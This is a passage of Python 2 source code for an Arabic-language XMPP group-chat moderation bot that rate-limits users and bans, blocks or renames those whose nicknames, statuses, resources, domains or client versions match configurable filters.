  FAST_filter_speed4[jid]['len']=0    	
  return
 
def filter_pres_start(m, text,type,query,iq,chat,jid,xs,cljid):

 if not jid in FAST_filter_speed2:
  FAST_filter_speed2[jid]={'time':0,'len':0} 
 if FAST_filter_speed2[jid]['len']>=3: 
  ban1(cljid, chat, " زيادة في تخطي الفلاتر ", jid)    
  FAST_filter_speed2[jid]['time']=time.time() 
  FAST_filter_speed2[jid]['len']=0  
 elif time.time()- FAST_filter_speed2[jid]['time']<=10:
  FAST_filter_speed2[jid]['len']+=1  
  return
 else: 
  i = xs_001(m, text)
  query.addRawXml(i.toXml())
  reactor.callFromThread(iq.send, xs['from'],)
  FAST_filter_speed2[jid]['time']=time.time() 
  FAST_filter_speed2[jid]['len']=0    	
  return
  
  
def chat3(m, text):
    body = None
    for x in m.elements():
        if x.name == 'body':
            try: body = x.__str__()
            except: pass
    ms = domish.Element(('jabber:client','message'))
    ms['to'] = m['to']
    ms['from'] = m['from']
    ms['type'] = m['type']
    ms.addElement("body", "jabber:client", text.decode('utf8'))
    return ms
	
def chat2(m, text,type,query,iq,chat,jid,xs,s):
	
 if not jid in FAST_filter_speed1:
  FAST_filter_speed1[jid]={'time':0,'len':0} 
 if FAST_filter_speed1[jid]['len']>=Traffic: 
  kick2(s, natox7x7)     
  FAST_filter_speed1[jid]['time']=time.time() 
  FAST_filter_speed1[jid]['len']=0  
 elif time.time()- FAST_filter_speed1[jid]['time']<=7:
  FAST_filter_speed1[jid]['len']+=1  
  return
 else: 
  i = chat3(m, text)
  query.addRawXml(i.toXml())
  reactor.callFromThread(iq.send, xs['from'],)
  FAST_filter_speed1[jid]['time']=time.time() 
  FAST_filter_speed1[jid]['len']=0    	
  return
  


def Muc_Filter_startx(m,msg,type,query,iq,chat,jid,xs,s):	
 if not jid in FAST_filter_speedx:
  FAST_filter_speedx[jid]={'time':0,'len':0} 
 if FAST_filter_speedx[jid]['len']>=Traffic: 
  kick2(s, "انت ممنوع من ارسال رسائل بسرعة")    
  FAST_filter_speedx[jid]['time']=time.time() 
  FAST_filter_speedx[jid]['len']=0    
 elif time.time()- FAST_filter_speedx[jid]['time']<=3:
  FAST_filter_speedx[jid]['len']+=1  
  return
 else: 

  i = msgx2x(m, msg,type)
  query.addRawXml(i.toXml())
  reactor.callFromThread(iq.send, xs['from'],)
  FAST_filter_speedx[jid]['time']=time.time() 
  FAST_filter_speedx[jid]['len']=0    
  return	
  
FAST_filter_speed = {}

def Muc_Filter_start(m,msg,type,query,iq,chat,jid,xs,s):	
 if not jid in FAST_filter_speed:
  FAST_filter_speed[jid]={'time':0,'len':0} 
 if FAST_filter_speed[jid]['len']>=Traffic: 
  kick2(s, natox7x7)     
  FAST_filter_speed[jid]['time']=time.time() 
  FAST_filter_speed[jid]['len']=0    
 elif time.time()- FAST_filter_speed[jid]['time']<=10:
  FAST_filter_speed[jid]['len']+=1  
  return
 else: 

  i = msgx2x(m, msg,type)
  query.addRawXml(i.toXml())
  reactor.callFromThread(iq.send, xs['from'],)
  FAST_filter_speed[jid]['time']=time.time() 
  FAST_filter_speed[jid]['len']=0    
  return	
  
def Muc_Filter(xs, cljid):

        if xs['type']!='set': return
        for query in xs.elements(): xmlns = query.uri
        if xmlns != MCF_NS: return
        xmlns, type, body, traf, jid, resource, m, nick, user = None, None, None, 0, None, None, None, None, None
        try: traf = sys.getsizeof(xs.toXml())
        except: pass
        iq = IQ(CLIENTS[cljid], 'result')
        iq['to'] = xs['from']
        iq['id'] = xs['id']
        query = iq.addElement('query', MCF_NS)
        if not xs.children or not xs.children[0].children: return
        for x in xs.children[0].children: m=x
        try: type = m['type']
        except: pass		
        chat = xs['from']
        ######  join room #######
        jid = m['from']
        resource = m['from']
        user = m['from']
        nick = m['to'][len(chat)+1:]
        domain = m['from']        
	
        try: status = [i for i in x.children if i.name=='status'][0].children[0]
        except: status = ""
        try: show = [i for i in x.children if i.name=='show'][0].children[0]
        except: show = ""		
        try: nodx = [i for i in x.children if i.name=='c'][0]
        except: nodx  = ""		
        try: node = nodx['node']
        except: node  = ""	
        try: verx = nodx['ver']
        except: verx  = ""	
        #avalon
        try: status2 = [i for i in x.children if i.name=='x'][0]
        except: status2  = ""	        
        try: _item = [i for i in status2.children if i.name=='history'][0]
        except: _item  = ""        
        try: maxchars = _item['maxchars']
        except: maxchars  = "1"
        try: maxstanzas = _item['maxstanzas']
        except: maxstanzas  = "1"			
        #avalon
        try:	
                 if "off" not in FILTER_Bombas:   		
                    if "1.0.7" in verx:
                     ban1(cljid, chat,  "(زومبي)", jid)				
                     filter_pres_start(m, XFiltMSG[1],type,query,iq,chat,jid,xs,cljid)                     
                     return	
                    elif "1.0.5" in verx:
                     ban1(cljid, chat,  "(زومبي)", jid)				
                     filter_pres_start(m, XFiltMSG[1],type,query,iq,chat,jid,xs,cljid)                     
                     return						 
        except: pass
        try:	
         if "off" not in FILTER_Hack_BOT:   		#فلتر هاك بوت
          if int(maxchars) == 0 and int(maxstanzas) ==0:
           ban1(cljid, chat,  " (فلتر بوتات)", jid)                
           return 		   
        except: pass 
		
        if hasattr(jid, 'count'):
                if jid.count('/'): jid = jid.split('/')[0]
	
        if hasattr(resource, 'count'):
                if resource.count('/'): resource = resource.split('/')[1]
	
        if hasattr(user, 'count'):
                if user.count('@'): user = user.split('@')[0]
        if hasattr(domain, 'count'):
                if domain.count('@'): domain = domain.split('@')[1]                
        domainx = domain.split("/")[0]                
        if traf > Traffic1:
                ban1(cljid, chat, XFiltMSG[65], jid)
                return
        if "off" not in FILTER_China:        #فلتر الصيني
                if badchina(nick):
                        filter_pres_start(m, xmsgdarsh[0],type,query,iq,chat,jid,xs,cljid) 
                        return
        if "off" not in FILTER_China:        
                if badchina(status):
                        filter_pres_start(m, xmsgdarsh[1],type,query,iq,chat,jid,xs,cljid) 
                        return
        if "off" not in FILTER_China:        
                if badchina(resource):
                        filter_pres_start(m, xmsgdarsh[2],type,query,iq,chat,jid,xs,cljid) 
                        return  
        if len(user) >Max_Jid:   	#فلتر الايميل الطوير	                       					
         ban1(cljid, chat,  "(ايميل طويل)", jid)
         filter_pres_start(m, "الايميل الخاص بك طويل جدا تم فصلك نهائيا",type,query,iq,chat,jid,xs,cljid)                     
         return 						
        if not "no" in Filter_Os_Staert:						
         if not chat in NAWRS1:
          NAWRS1[chat] = {}
         if not jid in NAWRS1[chat]:	
          NAWRS1[chat][jid] = {'os':0,'ok':0,'band':0,'msg':0} 	
          write_file(NAWRS1_FILE, str(NAWRS1))			 
         if NAWRS1[chat][jid]['ok']<1  and type not in ['chat','groupchat']:		 
            i = xs_001(m, FILTER_BAD_OS[2])
            query.addRawXml(i.toXml())
            reactor.callFromThread(iq.send, xs['from'],)  
            NAWRS1[chat][jid]['ok']+=1  
            write_file(NAWRS1_FILE, str(NAWRS1))			   
            sss(chat,jid,resource,cljid)		   
            return	
	
         if NAWRS1[chat][jid]['os']>=1:
           i = xs_001(m, FILTER_BAD_OS[0]%(NAWRS1[chat][jid]['msg']))
           query.addRawXml(i.toXml())
           reactor.callFromThread(iq.send, xs['from'],)                     		 
           ban1(cljid, chat, NAWRS1[chat][jid]['msg'], jid)
           if 'yes' in MSG_BAD_OS:	
            if "www" not in NAWRS1[chat][jid]['band'].lower() and "http" not in NAWRS1[chat][jid]['band'].lower():		   
             msg(cljid,chat,FILTER_BAD_OS[1]% NAWRS1[chat][jid]['band'])		  
           NAWRS1[chat][jid]['ok']=0 
           NAWRS1[chat][jid]['os']=0   	
           NAWRS1[chat][jid]['band']=0  	
           NAWRS1[chat][jid]['msg']=0  	
           write_file(NAWRS1_FILE, str(NAWRS1))			   
           return	
        if Filter6:                                       		
                if checkjid1(jid, chat):
                 filter_pres_start(m, XFiltMSG[37],type,query,iq,chat,jid,xs,cljid)                     
                 return
                if Nick_nawrs(nick,chat):#اسماء كلي
                        for y in rmoz:
                         if y in nick:
                          nick=nick.replace(y,"")  
                        nick=nick.lower()
                        for x in BADNICK[chat].keys():
                         if x in nick:                                                               
                          filter_pres_start(m, "".join(BADNICK[chat][x]["حجب".decode('utf8')].keys()),type,query,iq,chat,jid,xs,cljid)                     
                          return
                if Nick_nawrsx(nick):#اسماء كلي
                        for y in rmoz:
                         if y in nick:
                          nick=nick.replace(y,"")  
                        nick=nick.lower()
                        for x in GBADNICK:
                         if x in nick:                                                               
                          filter_pres_start(m, "".join(GBADNICK[x]["حجب".decode('utf8')].keys()),type,query,iq,chat,jid,xs,cljid)                     
                          return
                if status_nawrs(status,chat):#اسماء كلي
                        for x in BANST[chat].keys():
                         if x in status:                                                               
                          filter_pres_start(m, "".join(BANST[chat][x]["حجب".decode('utf8')].keys()),type,query,iq,chat,jid,xs,cljid)                     
                          return
                if status_nawrsx(status):#اسماء كلي                                
                        for x in GBANST:
                         if x in status:
                          filter_pres_start(m, "".join(GBANST[x]["حجب".decode('utf8')].keys()),type,query,iq,chat,jid,xs,cljid)                     
                          return
                if checkall(status, chat):
                 filter_pres_start(m, XFiltMSG[35],type,query,iq,chat,jid,xs,cljid)                     
                 return
                if checkall(nick, chat):   
                 filter_pres_start(m, XFiltMSG[23],type,query,iq,chat,jid,xs,cljid)                     
                 return				
                if Gcheckall(status):
                 filter_pres_start(m, XFiltMSG[35],type,query,iq,chat,jid,xs,cljid)                     
                 return
                if Gcheckall(nick):
                 filter_pres_start(m, XFiltMSG[23],type,query,iq,chat,jid,xs,cljid)                     
                 return		
                try:	
                 if "off" not in FILTER_Caps:   		#فلتر الكابس
                    if capslist(node):                         
                                 filter_pres_start(m, "كابسك محجوب \n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                     
                                 return 								
                except: pass	

                try:	
                 if "off" not in FILTER_Bombas:   		#فلتر برامج البومبس
                    if node not in nobadverx and len(verx) > 17:
                     filter_pres_start(m, XFiltMSG[1],type,query,iq,chat,jid,xs,cljid)                     
                     return						
                except: pass
		
                try:	
                 if "off" not in FILTER_Avalon:   	#فلتر برنامج الافالون	
                    if node not in nobadverx and len(maxchars) > 2:
                     filter_pres_start(m, XFiltMSG[2],type,query,iq,chat,jid,xs,cljid)                     
                     return		
                except: pass 
        try:
                for x in BANRES[chat].keys():   #فلتر حجب الريسورسات
                        if x in resource:
                                if "حجب".decode('utf8') in BANRES[chat][x].keys():
                                 filter_pres_start(m, "ريسورسك محجوب \n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                     
                                 return 										
        except: pass
        
        try:
                for x in GBANRES:
                        if x in resource:     #فلتر حجب الريسورسات
                                if "حجب".decode('utf8') in GBANRES[x].keys():
                                 filter_pres_start(m, "ريسورسك محجوب\n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                                 
                                 return 										
        except: pass
        try:        #فلتر حجب السيرفرات
                if domainx in BANDO[chat].keys() and "حجب".decode('utf8') in BANDO[chat][domainx].keys() :
                 filter_pres_start(m, "سيرفرك محجوب\n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                 
                 return 						
        except: pass
        try:        #فلتر حجب السيرفرات
                if domainx in GBANDO and "حجب".decode('utf8') in GBANDO[domainx].keys() :
                 filter_pres_start(m, "سيرفرك محجوب\n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                 
                 return 						
        except: pass         
        try:
            for x in BANJID[chat].keys():    ##فلتر حجب الحسابات
                if x in user and "حجب".decode('utf8') in BANJID[chat][x].keys() :
                 filter_pres_start(m, "حسابك محجوب\n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                     
                 return 						
        except: pass
        try:
            for x in GBANJID:    #فلتر حجب الحسابات
                if x in user and "حجب".decode('utf8') in GBANJID[x].keys() :
                 filter_pres_start(m, "حسابك محجوب\n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                     
                 return 						
        except: pass  
        if Filter4:                
                if checkres(resource):
                        ban1(cljid, chat, XFiltMSG[3], jid)                        
                        i = xs_001(m, XFiltMSG[5]%(XFiltMSG[4]))
                        query.addRawXml(i.toXml())
                        reactor.callFromThread(iq.send, xs['from'],)
                        return
                if "off" not in FILTER_MINRES:						
                        if len(resource) < MIN_RESZ:    #فلتر الريسورس القصير
                         filter_pres_start(m, "فلتر الريسورس القصير \n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                     
                         return					
                if "off" not in FILTER_MAXRES:	#فلتر الريسورس الطويل
                        if not chat in MUC_res:
                         MUC_res[chat]={} 								 
                        try: 
                         MAX_RESZ= int("".join(str(MUC_LIN_FILTER["MaxRes"][chat])))						 
                        except: MAX_RESZ=MAX_RES						
                        if len(resource) >= MAX_RESZ and not len(resource) >= MAX_RES_flood:
                                try:
                                        if not 'res' in MUC_res[chat].keys() and "حجب".decode('utf8') in FILTER_MAXRES:
                                         filter_pres_start(m, XFiltMSG[11]%(MAX_RESZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return		
                                        if not 'res' in MUC_res[chat].keys() and "فصل".decode('utf8') in FILTER_MAXRES:
                                         ban1(cljid, chat,  "("+XFiltMSG[9]%(")"), jid)
                                         filter_pres_start(m, XFiltMSG[11]%(MAX_RESZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return                                                
                                        if MUC_res[chat]['res']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat,  "("+XFiltMSG[9]%(")"), jid)
                                         filter_pres_start(m, XFiltMSG[11]%(MAX_RESZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return 												
                                        if MUC_res[chat]['res']=='تعطيل'.decode('utf8'): pass						
                                        if MUC_res[chat]['res']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[11]%(MAX_RESZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return	
                                except:  ban1(cljid, chat, XFiltMSG[9]%(XFiltMSG[10]), jid)                                          
                if "off" not in FILTER_MAXRES_Flood:				
                        if len(resource) >= MAX_RES_flood:  		
                         ban1(cljid, chat,  XFiltMSG[12]%("."), jid)
                         filter_pres_start(m, XFiltMSG[12]%(XFiltMSG[4]),type,query,iq,chat,jid,xs,cljid)                     
                         return  		
		
		
        if Filter2:         
				
                if "off" not in FILTER_MINNICK and type not in ['chat','normal','groupchat']:		
                 if len(nick) < MINNICKZ:  #فلتر الاسم القصير
                  filter_pres_start(m, "فلتر الاسم القصير \n STRONG BOT [2022]",type,query,iq,chat,jid,xs,cljid)                     
                  return	                                                                  	
                if not chat in MUC_NICK_NEW:
                         MUC_NICK_NEW[chat]={}					
                nick_new_55=X_Filter_Change_Nick[8]
                if "تفعيل".decode('utf8') in MUC_NICK_NEW[chat].keys() and type == None:                     
                         user2=user.replace("a",nick_new_55["a"]).replace("t",nick_new_55["t"]).replace("b",nick_new_55["b"]).replace("c",nick_new_55["c"]).replace("d",nick_new_55["d"]).replace("e",nick_new_55["e"]).replace("f",nick_new_55["f"]).replace("g",nick_new_55["g"]).replace("h",nick_new_55["h"]).replace("i",nick_new_55["i"]).replace("j",nick_new_55["j"]).replace("k",nick_new_55["k"]).replace("l",nick_new_55["l"]).replace("m",nick_new_55["m"]).replace("n",nick_new_55["n"]).replace("o",nick_new_55["o"]).replace("p",nick_new_55["p"]).replace("q",nick_new_55["q"]).replace("r",nick_new_55["r"]).replace("s",nick_new_55["s"]).replace("u",nick_new_55["u"]).replace("v",nick_new_55["v"]).replace("w",nick_new_55["w"]).replace("x",nick_new_55["x"]).replace("y",nick_new_55["y"]).replace("z",nick_new_55["z"]).encode('utf-8')
                         i = xs_005(m, " | "+nick.replace(nick,"PROTECTION | ")+str(random.randrange(0,999)),'الروم تحت هيمنة بوت سترونج تم تغيير بياناتك بالكامل')
                         query.addRawXml(i.toXml())
                         reactor.callFromThread(iq.send, xs['from'],)
                         
                         
                         return
                if "تعطيل".decode('utf8') not in FILTER_MAXNICK and type not in ['chat','normal','groupchat']:		
                        if not chat in MUC_nick:
                         MUC_nick[chat]={} 		
                        try: 
                         MAXNICKZ= int("".join(str(MUC_LIN_FILTER["MaxNick"][chat])))						 
                        except: MAXNICKZ=MAXNICK  	#فلتر الاسم الطويل
						
                        try: 
                         MAXNICK_FloodZ= int("".join(str(MUC_LIN_FILTER["FloodNick"][chat])))						 
                        except: MAXNICK_FloodZ=MAXNICK_Flood 	#فلتر الاسم الفلود
						
                        if len(nick) >= MAXNICKZ and not len(nick) >= MAXNICK_FloodZ:
                                try:
                                        if not 'nick' in MUC_nick[chat].keys() and "حجب".decode('utf8') in FILTER_MAXNICK:
                                         filter_pres_start(m, XFiltMSG[14]%(MAXNICKZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return	                                                              
                                        if not 'nick' in MUC_nick[chat].keys() and "فصل".decode('utf8') in FILTER_MAXNICK:
                                         ban1(cljid, chat, XFiltMSG[13]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[14]%(MAXNICKZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return  												
                                        if not 'nick' in MUC_nick[chat].keys() and "تغيير".decode('utf8') in FILTER_MAXNICK:                                              
                                         filter_xs_003_start(m, nick.replace(nick,"| LONG NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                               
                                         return                                        
                                        if MUC_nick[chat]['nick']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[13]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[14]%(MAXNICKZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return  
                                        if MUC_nick[chat]['nick']=='تعطيل'.decode('utf8'): pass						
                                        if MUC_nick[chat]['nick']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[14]%(MAXNICKZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return	
                                        if MUC_nick[chat]['nick']=='تغيير'.decode('utf8'):                                             
                                         filter_xs_003_start(m, nick.replace(nick,"| LONG NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                              
                                         return   
                                except:  ban1(cljid, chat, XFiltMSG[13]%("."), jid)                               
                if "off" not in FILTER_MAXNICK_Flood  and type not in ['chat','normal','groupchat']:		
                        if len(nick) >= MAXNICK_FloodZ:
                                ban1(cljid, chat, XFiltMSG[15]%("."), jid)
                                filter_pres_start(m, XFiltMSG[15]%(XFiltMSG[4]),type,query,iq,chat,jid,xs,cljid)                     
                                return                                         
                if "off" not in FILTER_NICK   and type not in ['chat','normal','groupchat']: 
                        if not chat in MUC_nickr:
                         MUC_nickr[chat]={} 					
                        if Nick_Sp2(nick):           #فلتر الاسماء السيئة مسبات و اعلانات
                                try:
                                        if not 'nickr' in MUC_nickr[chat].keys() and "حجب".decode('utf8') in FILTER_NICK:
                                         filter_pres_start(m, XFiltMSG[17],type,query,iq,chat,jid,xs,cljid)                     
                                         return                                                                 
                                        if not 'nickr' in MUC_nickr[chat].keys() and "فصل".decode('utf8') in FILTER_NICK:
                                         ban1(cljid, chat, XFiltMSG[16]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[17],type,query,iq,chat,jid,xs,cljid)                     
                                         return	  
                                        if not 'nickr' in MUC_nickr[chat].keys() and "تغيير".decode('utf8') in FILTER_NICK:                                             
                                         filter_xs_003_start(m, nick.replace(nick,"| BAD NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                                
                                         return   												
                                        if MUC_nickr[chat]['nickr']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[16]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[17],type,query,iq,chat,jid,xs,cljid)                     
                                         return 												
                                        if MUC_nickr[chat]['nickr']=='تعطيل'.decode('utf8'):pass					
                                        if MUC_nickr[chat]['nickr']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[17],type,query,iq,chat,jid,xs,cljid)                     
                                         return  
                                        if MUC_nickr[chat]['nickr']=='تغيير'.decode('utf8'):
                                         filter_xs_003_start(m, nick.replace(nick,"| BAD NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                              
                                         return   
                                except:   ban1(cljid, chat, XFiltMSG[16]%(XFiltMSG[10]), jid)                                          
                if "off" not in FILTER_Nick_AbD :   
                        if not chat in MUC_nickzz:
                         MUC_nickzz[chat]={} 				
                        if Nick_room(nick):#adb        #فلتر الاسماء السيئة مسبات و اعلانات
                                try:
                                        if not 'nickzz' in MUC_nickzz[chat].keys() and "حجب".decode('utf8') in FILTER_Nick_AbD:
                                         filter_pres_start(m, XFiltMSG[18]%("."),type,query,iq,chat,jid,xs,cljid)                     
                                         return          
                                        if not 'nickzz' in MUC_nickzz[chat].keys() and "فصل".decode('utf8') in FILTER_Nick_AbD:
                                         ban1(cljid, chat, XFiltMSG[18]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[18]%("."),type,query,iq,chat,jid,xs,cljid)                     
                                         return  
                                        if not 'nickzz' in MUC_nickzz[chat].keys() and "تغيير" in FILTER_Nick_AbD:
                                         filter_xs_003_start(m, nick.replace(nick,"| BAD NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                               
                                         return   												
                                        if MUC_nickzz[chat]['nickzz']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[18]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[18]%("."),type,query,iq,chat,jid,xs,cljid)                     
                                         return 												
                                        if MUC_nickzz[chat]['nickzz']=='تعطيل'.decode('utf8'):
                                                pass						
                                        if MUC_nickzz[chat]['nickzz']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[18]%("."),type,query,iq,chat,jid,xs,cljid)                     
                                         return   
                                        if MUC_nickzz[chat]['nickzz']=='تغيير'.decode('utf8'):
                                         filter_xs_003_start(m, nick.replace(nick,"| BAD NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                                
                                         return
                                except:   ban1(cljid, chat, XFiltMSG[18]%("."), jid)                                          
                if "off" not in FILTER_Nick_Rep   and type not in ['chat','normal','groupchat']:   
                        if not chat in MUC_nickss:
                         MUC_nickss[chat]={}				
                        if SameChar(nick):#تكرار الاحرف في الاسم
                                try:
                                        if not 'nickss' in MUC_nickss[chat].keys() and "حجب".decode('utf8') in FILTER_Nick_Rep:                                
                                         filter_pres_start(m, XFiltMSG[20],type,query,iq,chat,jid,xs,cljid)                     
                                         return                                                                   
                                        if not 'nickss' in MUC_nickss[chat].keys() and "فصل".decode('utf8') in FILTER_Nick_Rep:
                                         ban1(cljid, chat, XFiltMSG[19], jid)  
                                         filter_pres_start(m, XFiltMSG[20]+"\n"+XFiltMSG[4],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if not 'nickss' in MUC_nickss[chat].keys() and "تغيير".decode('utf8') in FILTER_Nick_Rep:                                            
                                         filter_xs_003_start(m, nick.replace(nick,"| REPEAT NICK | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                               
                                         return	                                                
                                        if MUC_nickss[chat]['nickss']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[19], jid)  
                                         filter_pres_start(m, XFiltMSG[20]+"\n"+XFiltMSG[4],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if MUC_nickss[chat]['nickss']=='تعطيل'.decode('utf8'):pass						
                                        if MUC_nickss[chat]['nickss']=='تغيير'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[20],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if MUC_nickss[chat]['nickss']=='تغيير'.decode('utf8'):                                           
                                         filter_xs_003_start(m, nick.replace(nick,"| REPEAT NICK | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                                
                                         return	
                                except:   ban1(cljid, chat, XFiltMSG[19], jid)                                        
                if "off" not in FILTER_NICK_None   and type not in ['chat','normal','groupchat']:   
                        if not chat in MUC_nickz:
                         MUC_nickz[chat]={}				
                        if nick.isspace():           #فلتر الاسم الفارغ
                                try:
                                        if not 'nickz' in MUC_nickz[chat].keys() and "حجب".decode('utf8') in FILTER_NICK_None:                                                 
                                         filter_pres_start(m, XFiltMSG[22],type,query,iq,chat,jid,xs,cljid)                     
                                         return                                                              
                                        if not 'nickz' in MUC_nickz[chat].keys() and "فصل".decode('utf8') in FILTER_NICK_None:
                                         ban1(cljid, chat, XFiltMSG[21]%("."), jid)    
                                         filter_pres_start(m, XFiltMSG[22],type,query,iq,chat,jid,xs,cljid)                     
                                         return 													
                                        if not 'nickz' in MUC_nickz[chat].keys() and "تغيير".decode('utf8') in FILTER_NICK_None:                                          
                                         filter_xs_003_start(m, nick.replace(nick,"| NONE NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                                
                                         return											
                                        if MUC_nickz[chat]['nickz']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[21]%("."), jid)    
                                         filter_pres_start(m, XFiltMSG[22],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if MUC_nickz[chat]['nickz']=='تعطيل'.decode('utf8'):pass				
                                        if MUC_nickz[chat]['nickz']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[22],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if MUC_nickz[chat]['nickz']=='تغيير'.decode('utf8'):                                            
                                         filter_xs_003_start(m, nick.replace(nick,"| NONE NICK"+" | "+str(random.randrange(0,99))),type,query,iq,chat,jid,xs,cljid)                                                
                                         return
                                except:   ban1(cljid, chat, XFiltMSG[21]%("."), jid)                                                 		
		
		
        if Filter3:                
                if "off" not in FILTER_Status_AbD: 
                        if not chat in MUC_statusz:
                         MUC_statusz[chat]={}                  				 
                        if Status_room(status):     #فلتر الحالات السيئة مسبات و اعلانات
                                try:
                                        if not 'statusz' in MUC_statusz[chat].keys() and "حجب".decode('utf8') in FILTER_Status_AbD:                                                                
                                         filter_pres_start(m, XFiltMSG[34],type,query,iq,chat,jid,xs,cljid)                     
                                         return 														
                                        if not 'statusz' in MUC_statusz[chat].keys() and "فصل".decode('utf8') in FILTER_Status_AbD:
                                         ban1(cljid, chat, XFiltMSG[34], jid)
                                         filter_pres_start(m, XFiltMSG[34]+XFiltMSG[4],type,query,iq,chat,jid,xs,cljid)                     
                                         return 												
                                        if not 'statusz' in MUC_statusz[chat].keys() and "تغيير".decode('utf8') in FILTER_Status_AbD:                                             
                                         filter_xs_002_start(m, status.replace(status,"BAD STATUS"+" | "+"STRONG BOT"),type,query,iq,chat,jid,xs,cljid)
                                         return                                         
                                        if MUC_statusz[chat]['statusz']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[34], jid)
                                         filter_pres_start(m, XFiltMSG[34]+XFiltMSG[4],type,query,iq,chat,jid,xs,cljid)                     
                                         return 	
                                        if MUC_statusz[chat]['statusz']=='تعطيل'.decode('utf8'):pass						
                                        if MUC_statusz[chat]['statusz']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[34],type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if MUC_statusz[chat]['statusz']=='تغيير'.decode('utf8'):                                           
                                         filter_xs_002_start(m, status.replace(status,"BAD STATUS"+" | "+"STRONG BOT"),type,query,iq,chat,jid,xs,cljid)
                                         return 														
                                except:    ban1(cljid, chat, XFiltMSG[34], jid)       				
                if "off" not in FILTER_MAX_Status:	
                        if not chat in MUC_status:
                         MUC_status[chat]={} 	
                        try: 
                         MAXSTATUSZ= int("".join(str(MUC_LIN_FILTER["MaxStatus"][chat])))						 
                        except: MAXSTATUSZ=MAXSTATUS  	#فلتر الحالات الطويلة
                        try: 
                         MAXSTATUS_FloodZ= int("".join(str(MUC_LIN_FILTER["FloodStatus"][chat])))						 
                        except: MAXSTATUS_FloodZ=MAXSTATUS_Flood  	
						
                        if len(status) >= MAXSTATUSZ and not len(status) >= MAXSTATUS_FloodZ:
                                try:
                                        if not 'status' in MUC_status[chat].keys() and "حجب".decode('utf8') in FILTER_MAX_Status:
                                         filter_pres_start(m, XFiltMSG[28]%(MAXSTATUSZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return 														
                                        if not 'status' in MUC_status[chat].keys() and "فصل".decode('utf8') in FILTER_MAX_Status:
                                         ban1(cljid, chat, XFiltMSG[27]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[28]%(MAXSTATUSZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                        if not 'status' in MUC_status[chat].keys() and "تغيير".decode('utf8') in FILTER_MAX_Status:                                              
                                         filter_xs_002_start(m, status[0:MAXSTATUSZ]+XFiltMSG[29],type,query,iq,chat,jid,xs,cljid)
                                         return  										
                                        if MUC_status[chat]['status']=='تغيير'.decode('utf8'):                                              
                                         filter_xs_002_start(m, status[0:MAXSTATUSZ]+XFiltMSG[29],type,query,iq,chat,jid,xs,cljid)
                                         return 
                                        if MUC_status[chat]['status']=='فصل'.decode('utf8'):
                                         ban1(cljid, chat, XFiltMSG[27]%("."), jid)
                                         filter_pres_start(m, XFiltMSG[28]%(MAXSTATUSZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return 												
                                        if MUC_status[chat]['status']=='تعطيل'.decode('utf8'): pass						
                                        if MUC_status[chat]['status']=='حجب'.decode('utf8'):
                                         filter_pres_start(m, XFiltMSG[28]%(MAXSTATUSZ),type,query,iq,chat,jid,xs,cljid)                     
                                         return 
                                except:    ban1(cljid, chat, XFiltMSG[27]%("."), jid)                                     
                if "off" not in FILTER_MAX_Status_Flood:		
                        if len(status) > MAXSTATUS_FloodZ:
                         ban1(cljid, chat, XFiltMSG[30]%("."), jid)
                         filter_pres_start(m, XFiltMSG[30]%(XFiltMSG[4]),type,query,iq,chat,jid,xs,cljid)                     
                         return 								
